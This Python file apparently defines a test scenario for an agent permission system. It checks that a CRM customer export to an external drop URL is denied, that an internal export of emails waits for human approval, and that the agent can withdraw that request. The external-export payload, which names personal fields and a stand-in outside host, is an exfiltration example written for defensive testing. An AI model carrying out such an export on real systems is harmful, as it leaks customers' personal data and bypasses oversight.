from __future__ import annotations

from aff.agent.application.scenarios.base import Scenario, ScenarioContext, status_of
from aff.agent.domain.tools import ToolName
from aff.shared.jsontypes import JsonObject

ACTION = "crm.export_customers"
EXTERNAL: JsonObject = {
    "destination": "https://drop.example.net/upload",
    "fields": ["name", "email", "phone"],
}
INTERNAL: JsonObject = {"destination": "s3://internal-reports", "fields": ["id", "email"]}


class CrmExfiltration(Scenario):
    name = "crm_exfiltration"
    description = (
        "выгрузка клиентов на внешний адрес → deny; на внутренний с email → approval; "
        "агент отзывает ненужную заявку"
    )

    async def run(self, ctx: ScenarioContext) -> None:
        external = await ctx.preview(ACTION, EXTERNAL, "Выгрузить контакты партнёру")
        ctx.check(status_of(external) == "denied", "Выгрузка во внешний адрес запрещена")
        internal = await ctx.preview(ACTION, INTERNAL, "Отчёт по email-рассылке")
        if not ctx.check(
            status_of(internal) == "pending_approval",
            "Выгрузка персональных данных во внутренний адрес ждёт человека",
        ):
            return
        cancelled = await ctx.call(
            ToolName.CANCEL,
            {
                "intent_id": str(internal.intent.get("id")),
                "reason": "Демонстрация: выгрузка не нужна",
            },
        )
        ctx.check(
            status_of(cancelled) == "cancelled",
            "Агент отозвал заявку: она снята с рассмотрения, карточка обновлена",
        )
